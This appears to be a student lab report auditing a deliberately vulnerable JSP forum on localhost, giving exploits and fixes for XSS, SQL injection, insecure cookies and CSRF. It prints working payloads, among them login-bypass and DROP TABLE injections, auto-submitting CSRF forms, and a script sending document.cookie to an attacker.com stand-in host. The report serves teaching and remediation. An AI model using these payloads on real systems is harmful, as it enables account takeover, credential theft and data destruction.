## 1. XSS, SQLi, and Cookies

### 1.1 Forum jSP

For the forum using SpotBugs we detected 2 different vulnerabilities:
- XSS
- SQLi


#### 1.1.1. Forum XSS

```js
out.print("<td><a href='forumposts.jsp?postid=" + rs.getString("postid") + "'>"
    + rs.getString("title") + "</a></td>");

out.print("<a href='UserDetails.jsp?username=" + rs.getString("user") + "'>"
    + rs.getString("user") + "</a>");
```

**Exploit:** 

This can be exploited by posting using this as the tittle:

`<script>alert('XSS')</script>`

It gets stored in the DB, and every time the forum page loads, it executes for every user. That's persistent/stored XSS.

**Fix:**

Import this in order to apply the following changes:

`<%@page import="org.apache.commons.text.StringEscapeUtils"%>`

```js
String safeTitle = StringEscapeUtils.escapeHtml4(rs.getString("title"));
String safePostId = StringEscapeUtils.escapeHtml4(rs.getString("postid"));
String safeUsername = StringEscapeUtils.escapeHtml4(rs.getString("user"));

out.print("<td><a href='forumposts.jsp?postid=" + safePostId + "'>"
    + safeTitle + "</a></td>");

out.print("<a href='UserDetails.jsp?username=" + safeUsername + "'>"
    + safeUsername + "</a>");
```


#### 1.1.2. Forum SQLi

```js
stmt.executeUpdate("INSERT into posts(content,title,user) values ('"
    + content + "','" + title + "','" + user + "')");
```

This happens content, title, and user all come directly from request.getParameter() — raw user input concatenated into SQL. Classic SQLi.

**Exploit:** 

This can be exploited by using this as the form tittle:

`test', 'x', 'x'); DROP TABLE posts; --`

**Fix:**

To fix this code, we should replace this block:

```js
if(con != null && !con.isClosed()) {
    Statement stmt = con.createStatement();   
    stmt.executeUpdate("INSERT into posts(content,title,user) values ('"
        + content + "','" + title + "','" + user + "')");
    out.print("Successfully posted");
}
```

With prepared statements, like this: 

```js
if(con != null && !con.isClosed()) {
    // use session value directly, ignore the hidden field
    String safeUser = (session.getAttribute("user") != null) 
                        ? session.getAttribute("user").toString() 
                        : "Anonymous";
    
    PreparedStatement ps = con.prepareStatement(
        "INSERT INTO posts(content, title, user) VALUES (?, ?, ?)"
    );
    ps.setString(1, content);
    ps.setString(2, title);
    ps.setString(3, safeUser); // use session, not request param
    ps.executeUpdate();
    out.print("Successfully posted");
}
```

#### 1.1.3. Forum Cookies
 



### 1.2 ForumPosts jSP

#### 1.2.1. ForumPosts XSS


```js
out.print("<b style='font-size:22px'>Title:" + rs.getString("title") + "</b>"); 
out.print("<br/>-  Posted By " + rs.getString("user")); 
out.print("<br/><br/>Content:<br/>" + rs.getString("content"));
```

All three fields (title, user, content) printed raw from DB. If someone stored `<script>alert(1)</script>` as content via forum.jsp, it executes here.

**Fix:**

```js
String safeTitle   = StringEscapeUtils.escapeHtml4(rs.getString("title"));
String safeUser    = StringEscapeUtils.escapeHtml4(rs.getString("user"));
String safeContent = StringEscapeUtils.escapeHtml4(rs.getString("content"));

out.print("<b style='font-size:22px'>Title:" + safeTitle + "</b>");
out.print("<br/>- Posted By " + safeUser);
out.print("<br/><br/>Content:<br/>" + safeContent);
```

#### 1.2.2. ForumPosts SQLi

```js
rs = stmt.executeQuery("select * from posts where postid=" + postid);
```

postid comes straight from the URL (?postid=1) with zero sanitization. This is exactly what sqlmap targets in the assignment example.

**Exploit:**

https://localhost:8081/vulnerability/forumposts.jsp?postid=1 OR 1=1

https://localhost:8081/vulnerability/forumposts.jsp?postid=1 UNION SELECT null,username,password,null FROM users--

**Fix:**

Import this in order to apply the following changes:

`<%@page import="java.sql.PreparedStatement"%>`

```js
PreparedStatement ps = con.prepareStatement("SELECT * FROM posts WHERE postid = ?");
ps.setInt(1, Integer.parseInt(postid));
ResultSet rs = ps.executeQuery();
```

#### 1.2.3. ForumPosts Password Cookies



### 1.3 ForumUsers

#### 1.3.1. ForumUsers XSS

```js
out.print("<a href='UserDetails.jsp?username=" + rs.getString("username") + "'>"
    + rs.getString("username") + "</a>");
```

The page fetches all usernames from the database and renders them directly into HTML:
No escaping whatsoever. Whatever is stored in the username column gets printed raw into the page's HTML. This means if a username contains HTML or JavaScript, the browser will interpret it as code instead of text.

**Exploit:**

Step 1 — Register an account with a malicious username. Go to the Register page and create an account with this as the username:

`<script>alert('XSS from username')</script>`

Step 2 — Visit the forum users list. Navigate to:

https://localhost:8081/vulnerability/forumUsersList.jsp


The browser sees the `<script>` tag and executes it. Every user who visits the forum users list page gets hit. That's what makes this persistent/stored XSS rather than reflected. The payload lives in the database and fires for anyone who loads the page.
A real attacker wouldn't waste it on alert() — they'd do something like:
 
`javascript<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>`

Which silently sends the victim's session cookie to an external server, allowing session hijacking.

**Fix:**

```js
String safeUsername = StringEscapeUtils.escapeHtml4(rs.getString("username"));

out.print("<a href='UserDetails.jsp?username=" + safeUsername + "'>"
    + safeUsername + "</a>");
```

### 1.2 Login

#### 1.2.1. Login XSS

Several XSS warnings were flagged by SpotBugs across the login-related files. Most are false positives

The only real XSS vulnerability found in the login pages is in `login.jsp`, where cookie values are read and printed directly into the HTML form fields:

```java
out.print(username);
out.print(password);
```

These values come from cookies (`username` and `password`) which are set client-side and can be freely modified by an attacker. If a malicious value is stored in those cookies, it gets rendered raw into the page HTML.

**Exploit:**

Using a browser or ZAP, set the `username` cookie to:

`<script>alert('XSS')</script>`

Then visit the login page — the script executes because the cookie value is printed directly into the `value` attribute of the input field without escaping.

**Fix:**

Import at the top of `login.jsp`:

`<%@page import="org.apache.commons.text.StringEscapeUtils"%>`

```java
out.print(StringEscapeUtils.escapeHtml4(username));
out.print(StringEscapeUtils.escapeHtml4(password));
```

---

#### 1.2.2. Login SQLi

Both `AdminLogin` and `LoginValidator` build SQL queries by concatenating raw user input.

**Vulnerable code in `AdminLogin`:**

```java
rs = stmt.executeQuery("select * from users where username='" + user 
    + "' and password='" + pass + "' and privilege='admin'");
```

**Vulnerable code in `LoginValidator`:**

```java
rs = stmt.executeQuery("select * from users where username='" + user
    + "' and password='" + pass + "'");
```

Both `user` and `pass` come directly from `request.getParameter()` with no sanitization.

**Exploit:**

Classic authentication bypass — enter this as the username in the login form:

`' OR '1'='1`

Produces:

```sql
select * from users where username='' OR '1'='1' and password='...'
```

This condition is always true, bypassing authentication entirely without knowing any credentials.

**Fix for `AdminLogin`:**

```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password = ? AND privilege = 'admin'"
);
ps.setString(1, user);
ps.setString(2, pass);
ResultSet rs = ps.executeQuery();
```

**Fix for `LoginValidator`:**

```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password = ?"
);
ps.setString(1, user);
ps.setString(2, pass);
ResultSet rs = ps.executeQuery();
```

Add the import to both files:

`<%@page import="java.sql.PreparedStatement"%>`

---

#### 1.2.3. Login Cookies

Both `AdminLogin` and `LoginValidator` create cookies without `HttpOnly` or `Secure` flags.

**Vulnerable code in `AdminLogin`:**

```java
Cookie privilege = new Cookie("privilege", "admin");
privilege.setPath(request.getContextPath());
response.addCookie(privilege);
```

**Vulnerable code in `LoginValidator`:**

```java
Cookie privilege = new Cookie("privilege", "user");
Cookie username = new Cookie("username", user);
Cookie password = new Cookie("password", pass);
```

Three problems:

1. **No `HttpOnly` flag** — cookies are accessible via `document.cookie` in JavaScript, meaning any XSS vulnerability can steal them directly
2. **No `Secure` flag** — cookies can be transmitted over plain HTTP, exposing them to network interception
3. **Password stored in a cookie in plaintext** — storing credentials in a cookie is itself a serious vulnerability regardless of flags

**Exploit:**

Combined with the XSS vulnerabilities found earlier, an attacker can steal the session using:

`<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>`

This sends the `privilege`, `username`, and `password` cookies to the attacker's server because `HttpOnly` is not set.

**Fix:**

```java
Cookie privilege = new Cookie("privilege", "user");
privilege.setHttpOnly(true); // blocks JS access
privilege.setSecure(true);   // HTTPS only

Cookie username = new Cookie("username", user);
username.setHttpOnly(true);
username.setSecure(true);

// remove the password cookie entirely — never store credentials in cookies
```

For `AdminLogin`:

```java
Cookie privilege = new Cookie("privilege", "admin");
privilege.setPath(request.getContextPath());
privilege.setHttpOnly(true);
privilege.setSecure(true);
response.addCookie(privilege);
```

### 1.3 Password Recovery

#### 1.3.1. Password Recovery XSS

The only real XSS vulnerability in the password recovery flow is in `forgotpassword.jsp`, where the username and password are fetched from the DB and printed raw:

```java
out.print("Hello " + rs.getString("username") + ", <b class='success'> Your Password is: " + rs.getString("password"));
```

If a malicious username was stored in the DB (e.g. via a crafted registration), it would execute here when the password recovery page renders it.

**Exploit:**

Register an account with this as the username:

`<script>alert('XSS')</script>`

Then trigger the password recovery for that account. The script executes when the page renders the username from the DB.

**Fix:**

Import at the top of `forgotpassword.jsp`:

`<%@page import="org.apache.commons.text.StringEscapeUtils"%>`

```java
out.print("Hello " + StringEscapeUtils.escapeHtml4(rs.getString("username")) 
    + ", <b class='success'> Your Password is: " 
    + StringEscapeUtils.escapeHtml4(rs.getString("password")));
```

---

#### 1.3.2. Password Recovery SQLi

Two SQL injection vulnerabilities exist in the password recovery flow.

**Vulnerable code in `forgotpassword.jsp`:**

```java
rs = stmt.executeQuery("select * from users where username='"
    + request.getParameter("username").trim()
    + "' and secret='" + request.getParameter("secret") + "'");
```

Both `username` and `secret` come directly from POST parameters with no sanitization.

**Vulnerable code in `changepassword.jsp`:**

```java
stmt.executeUpdate("Update users set password='" + pass + "' where id=" + id);
```

`pass` comes from `request.getParameter("password")` and is concatenated directly. `id` comes from the session so it is not injectable, but `pass` is enough.

**Exploit for `forgotpassword.jsp`:**

Enter this as the username in the recovery form:

`' OR '1'='1`

Produces:

```sql
select * from users where username='' OR '1'='1' and secret='...'
```

This returns the first user in the DB, bypassing the secret question entirely.

**Exploit for `changepassword.jsp`:**

Enter this as the new password:

`anything' WHERE id=1; --`

Produces:

```sql
Update users set password='anything' WHERE id=1; --' where id=...
```

This updates the admin's password instead of the logged-in user's.

**Fix for `forgotpassword.jsp`:**

```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND secret = ?"
);
ps.setString(1, request.getParameter("username").trim());
ps.setString(2, request.getParameter("secret"));
ResultSet rs = ps.executeQuery();
```

**Fix for `changepassword.jsp`:**

```java
PreparedStatement ps = con.prepareStatement(
    "UPDATE users SET password = ? WHERE id = ?"
);
ps.setString(1, pass);
ps.setInt(2, Integer.parseInt(id));
ps.executeUpdate();
```

Add the import to both files:

`<%@page import="java.sql.PreparedStatement"%>`

---

#### 1.3.3. Password Recovery Cookies



### 1.4 Change Info

#### 1.4.1. Change Info XSS

The `info` parameter from the request is used only in a SQL statement and never printed back to the page, so there is no reflected XSS vector here.

---

#### 1.4.2. Change Info SQLi

Two SQL injection vulnerabilities exist in `changeinfo.jsp`, both updating user fields with raw request parameters.

**Vulnerable code:**

```java
String info = request.getParameter("info");
String id = session.getAttribute("userid").toString();

stmt.executeUpdate("Update users set about='" + info + "' where id=" + id);
```

```java
stmt.executeUpdate("Update users set email='" + email + "' where id=" + id);
```

`info` and `email` come directly from `request.getParameter()`. `id` comes from the session so it is not injectable, but the other two parameters are enough.

**Exploit:**

Enter this as the info field:

`anything' WHERE id=1; --`

Produces:

```sql
Update users set about='anything' WHERE id=1; --' where id=...
```

This overwrites the admin's `about` field instead of the logged-in user's, by hijacking the WHERE clause.

**Fix:**

```java
PreparedStatement ps = con.prepareStatement(
    "UPDATE users SET about = ? WHERE id = ?"
);
ps.setString(1, info);
ps.setInt(2, Integer.parseInt(id));
ps.executeUpdate();
```

```java
PreparedStatement ps = con.prepareStatement(
    "UPDATE users SET email = ? WHERE id = ?"
);
ps.setString(1, email);
ps.setInt(2, Integer.parseInt(id));
ps.executeUpdate();
```

Add the import at the top of `changeinfo.jsp`:

`<%@page import="java.sql.PreparedStatement"%>`

---

#### 1.4.3. Change Info Cookies




## 2. CSRF

### 2.1 Change Password

#### Attack

CSRF works because browsers automatically attach cookies to every request, regardless of where the request originated. Since `changepassword.jsp` only checks that the user is logged in via session, any page can trigger it on the victim's behalf.

An attacker hosts this malicious page:

```html
<html>
  <body>
    <form id="csrf" action="https://localhost:8081/changepassword.jsp" method="POST">
      <input type="hidden" name="password" value="hacked"/>
      <input type="hidden" name="confirmpassword" value="hacked"/>
      <input type="hidden" name="change" value="Change"/>
    </form>
    <script>document.getElementById('csrf').submit();</script>
  </body>
</html>
```

If a logged-in victim visits this page, the form auto-submits silently. The browser includes the victim's session cookies automatically and the server processes it as a legitimate password change.

#### Fix — Synchronization Token

The synchronization token scheme works as follows:
1. When the form page loads, the server generates a random token and stores it in the session
2. The token is embedded as a hidden field in the form
3. On POST, the server checks the submitted token matches the one in the session
4. An attacker's page cannot know the token, so forged requests are rejected

Generate and store the token when the page loads:

```jsp
if(session.getAttribute("csrfToken") == null) {
    String token = java.util.UUID.randomUUID().toString();
    session.setAttribute("csrfToken", token);
}
String csrfToken = session.getAttribute("csrfToken").toString();
```

Add the hidden field inside the form:

```html
<input type="hidden" name="csrfToken" value="<%= csrfToken %>"/>
```

Validate before processing the POST:

```jsp
String submittedToken = request.getParameter("csrfToken");
if(submittedToken == null || !submittedToken.equals(csrfToken)) {
    out.print("<b class='fail'>Invalid request - CSRF token mismatch</b>");
} else {
    // process password change normally
    // regenerate token after successful use
    session.setAttribute("csrfToken", java.util.UUID.randomUUID().toString());
}
```

---

### 2.2 Change Info

#### Attack

`change-info.jsp` uses `method="GET"`, making the attack even simpler — no form needed. A single image tag is enough:

```html
<img src="https://localhost:8081/change-info.jsp?info=hacked&change=Change"/>
```

The victim's browser loads this "image", which triggers the GET request with session cookies attached, silently updating their info.

ZAP confirms the vulnerability through a passive scan alert on `change-info.jsp`:

> **Cookie Without SameSite Attribute** — `https://localhost:8081/vulnerability/csrf/change-info.jsp`

The absence of the `SameSite` attribute on cookies means the browser will attach them to cross-origin requests, which is exactly what a CSRF attack relies on.

#### Fix - Synchronization Token + Switch to POST

State-changing operations should never use GET, so the form method must be changed first. Then the same token scheme is applied.

Change the form method:

```html
<form action="change-info.jsp" method="POST">
```

Generate and store the token when the page loads:

```jsp
if(session.getAttribute("csrfToken") == null) {
    String token = java.util.UUID.randomUUID().toString();
    session.setAttribute("csrfToken", token);
}
String csrfToken = session.getAttribute("csrfToken").toString();
```

Add the hidden field inside the form:

```html
<input type="hidden" name="csrfToken" value="<%= csrfToken %>"/>
```

Validate before processing:

```jsp
String submittedToken = request.getParameter("csrfToken");
if(submittedToken == null || !submittedToken.equals(csrfToken)) {
    out.print("<b class='fail'>Invalid request - CSRF token mismatch</b>");
} else {
    // process info change normally
    session.setAttribute("csrfToken", java.util.UUID.randomUUID().toString());
}
```

## 3. Other Vulnerabilities - 1 example for each different vuln - chosing based on SPotBugs or Zap
### 3.1 
### 3.2 
### 3.3 

---

**Cookie Without SameSite Attribute**

ZAP also flagged that cookies are set without a `SameSite` attribute. This attribute controls whether cookies are sent on cross-origin requests. Without it, browsers default to `SameSite=None` or `Lax` depending on the browser, potentially allowing cookies to be sent in CSRF attacks.

**Fix:**

```java
cookie.setAttribute("SameSite", "Strict");
```

`Strict` means the cookie is never sent on cross-origin requests, completely blocking CSRF even without a token.


## References